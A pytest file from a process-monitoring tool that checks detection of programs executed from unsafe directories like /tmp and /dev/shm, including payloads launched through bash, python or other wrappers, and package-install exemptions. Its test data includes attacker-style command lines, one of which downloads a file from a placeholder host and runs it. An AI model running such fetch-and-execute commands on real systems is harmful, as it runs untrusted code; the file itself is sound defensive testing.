# -*- coding: utf-8 -*-
# ==============================================================================
# FILE: tests/test_unsafe_path_evasion.py
# DESCRIPTION: Detection of execution from an unsafe directory, including when the payload runs through an interpreter.
#
# Regression seen in the distributed lab test: eight "/bin/bash /dev/shm/miner.sh" processes ran at the same time and
# only
# one was marked UNSAFE. The checks looked at the start of the command line or at /proc/PID/exe, and in both cases what
# appears is the interpreter (/bin/bash), not the payload in /dev/shm. Calling the code through an interpreter is the
# simplest evasion there is.
#
# AUTHOR: Mario Luz (Sys-Inspector Project)
# ==============================================================================

import pytest

from src.collectors.process_tree import unsafe_path_in_cmdline


def test_detects_payload_run_by_an_interpreter():
    """The case that escaped: the payload is in an argument, not in the executable."""
    assert unsafe_path_in_cmdline("/bin/bash /dev/shm/miner.sh") == "/dev/shm/miner.sh"
    assert unsafe_path_in_cmdline("python3 /tmp/implant.py") == "/tmp/implant.py"
    assert unsafe_path_in_cmdline("/usr/bin/perl /var/tmp/x.pl") == "/var/tmp/x.pl"


def test_detects_direct_execution():
    """The simple case is still detected."""
    assert unsafe_path_in_cmdline("/tmp/evil.sh --daemon") == "/tmp/evil.sh"


def test_detects_payload_in_a_later_argument():
    """The path may be at any position of the line."""
    assert unsafe_path_in_cmdline("bash -c -x /dev/shm/p.sh") == "/dev/shm/p.sh"


def test_ignores_legitimate_command_lines():
    """Normal system commands do not become an alert."""
    for cmd in ("/usr/lib/systemd/systemd --switched-root --system",
                "/usr/sbin/sshd -D", "/usr/bin/python3 /usr/bin/app.py",
                "nginx: worker process"):
        assert unsafe_path_in_cmdline(cmd) is None, cmd


def test_does_not_match_similar_directory_names():
    """"/tmpfs" or "/var/tmpdata" are not the unsafe directories."""
    assert unsafe_path_in_cmdline("/opt/tmpdata/app") is None
    assert unsafe_path_in_cmdline("/tmpfs/x") is None


def test_handles_quotes_and_missing_input():
    """A quoted argument and an empty input do not break detection."""
    assert unsafe_path_in_cmdline('bash "/tmp/x.sh"') == "/tmp/x.sh"
    assert unsafe_path_in_cmdline("") is None
    assert unsafe_path_in_cmdline(None) is None


# ------------------------------------------------------------------------------
# F-485: A PATH THAT IS ONLY CITED IS NOT AN EXECUTION
# ------------------------------------------------------------------------------
@pytest.mark.parametrize("cmd", [
    "mktemp -d /tmp/run-crons.ab12", "rm -rf /tmp/run-crons.ab12", "vim /tmp/notas.txt",
    "tar czf /tmp/b.tgz /etc", "timeout 10 rm /tmp/x", "sudo -u ana cp /tmp/a /tmp/b",
    "flock /tmp/trava /usr/bin/app", "env TMPDIR=/tmp/x /usr/bin/app", "bash /usr/bin/app /tmp/dados",
    "bash -c rm -rf /tmp/x", "bash -c 'ls /tmp/a; cat /tmp/b'", "python3 -m http.server -d /tmp/x",
    "python3 /usr/bin/app.py --saida /tmp/x", "gpg-agent --homedir /var/tmp/zypp.x/keys --daemon",
    "TMP=/tmp/x /usr/bin/app", "xargs -a /tmp/lista rm", "awk -f /usr/share/x.awk /tmp/dados"])
def test_caminho_citado_nao_e_execucao(cmd):
    """FAILS on 2.0.3."""
    assert unsafe_path_in_cmdline(cmd) is None


@pytest.mark.parametrize("cmd,esperado", [
    ("nohup /tmp/x --d", "/tmp/x"), ("env A=1 /tmp/x", "/tmp/x"), ("timeout -k 5 10 /tmp/x", "/tmp/x"),
    ("sudo -u ana /tmp/x", "/tmp/x"), ("nice -n 5 bash /tmp/x.sh", "/tmp/x.sh"), ("nice -n5 /tmp/x", "/tmp/x"),
    ("setsid nohup python3.6 -u /dev/shm/a.py", "/dev/shm/a.py"), ("bash -x /tmp/x.sh", "/tmp/x.sh"),
    ("bash -c 'cd /; /tmp/x'", "/tmp/x"), ("sh -c curl -o /tmp/a http://h/a && /tmp/a", "/tmp/a"),
    ("sh -c . /tmp/x.sh", "/tmp/x.sh"), ("bash --rcfile /tmp/rc", "/tmp/rc"), ("java -jar /tmp/x.jar", "/tmp/x.jar"),
    ("java -cp /opt/l -jar /tmp/x.jar", "/tmp/x.jar"), ("node -r /tmp/m.js app.js", "/tmp/m.js"),
    ("/lib64/ld-linux-x86-64.so.2 /tmp/x", "/tmp/x"), ("busybox sh /tmp/x", "/tmp/x"), ("awk -f /tmp/x.awk f", "/tmp/x.awk"),
    ("A=1 /tmp/x", "/tmp/x"), ("python3 -W ignore /tmp/x.py", "/tmp/x.py"), ("flock /tmp/trava /tmp/x", "/tmp/x"),
    ("bash -c \"bash -c '/tmp/x'\"", "/tmp/x")])
def test_execucao_por_tras_de_outro_comando(cmd, esperado):
    assert unsafe_path_in_cmdline(cmd) == esperado


def _no(pid, ppid, cmd, exe=None, tags=(), motivos=()):
    from src.collectors.process_tree import ProcessNode
    n = ProcessNode(pid, ppid, cmd, 0)
    n.exe_path, n.context_tags, n.detection_reasons = exe, list(tags), list(motivos)
    return n


def _pontuar(*nos):
    from src.collectors.process_tree import ProcessTree
    arvore = ProcessTree.__new__(ProcessTree)
    arvore.nodes = dict((n.pid, n) for n in nos)
    arvore.aggregate_stats()
    return arvore.nodes


def test_um_fato_conta_um_sinal():
    """FAILS on 2.0.3: execution and library were both added, and every case was Critical."""
    motivo = "Executed from unsafe path: /tmp/x [+2]"
    lib = "Unsafe Library Path: /tmp/l.so [+1]"
    nos = _pontuar(_no(10, 1, "/tmp/x", "/tmp/x", ["UNSAFE"], [motivo]),
                   _no(11, 1, "app", "/usr/bin/app", ["UNSAFE"], [lib]),
                   _no(12, 1, "./x", "/tmp/x"),
                   _no(13, 1, "/tmp/x", "/tmp/x", ["UNSAFE"], [motivo, lib]),
                   _no(14, 1, "rm /tmp/x", "/usr/bin/rm"))
    assert [nos[p].anomaly_score for p in (10, 11, 12, 13, 14)] == [2, 1, 2, 3, 0]


@pytest.mark.parametrize("pai,cmd,pontos", [
    ("/usr/bin/rpm", "/bin/sh /var/tmp/rpm-tmp.AbC 1", 0),
    ("/tmp/rpm", "/bin/sh /var/tmp/rpm-tmp.AbC 1", 2),
    ("/usr/bin/bash", "/bin/sh /var/tmp/rpm-tmp.AbC 1", 2),
    ("/usr/bin/rpm", "/bin/sh /var/tmp/outro.sh", 2)])
def test_script_de_instalacao_de_pacote(pai, cmd, pontos):
    """The file name alone proves nothing: the installed package manager has to be the parent."""
    motivo = "Executed from unsafe path: %s [+2]" % cmd.split()[1]
    nos = _pontuar(_no(20, 1, "rpm -U x", pai), _no(21, 20, cmd, "/usr/bin/bash", ["UNSAFE"], [motivo]))
    assert nos[21].anomaly_score == pontos
    assert ("UNSAFE" in nos[21].context_tags) == bool(pontos) == bool(nos[21].detection_reasons)


@pytest.mark.parametrize("abertos,pontos", [({"/var/lib/rpm/.rpm.lock"}, 0), (set(), 2)])
def test_script_de_instalacao_do_dnf_em_python(abertos, pontos):
    """[F-859] The process tree follows the same proof as the finding: the lock of the package database."""
    cmd = "/bin/sh /var/tmp/rpm-tmp.AbC 1"
    pai = _no(20, 1, "/usr/bin/dnf -y install x", "/usr/bin/python3.9")
    pai.open_files = abertos
    nos = _pontuar(pai, _no(21, 20, cmd, "/usr/bin/bash", ["UNSAFE"], ["Executed from unsafe path: x [+2]"]))
    assert nos[21].anomaly_score == pontos
    assert ("UNSAFE" in nos[21].context_tags) == bool(pontos)
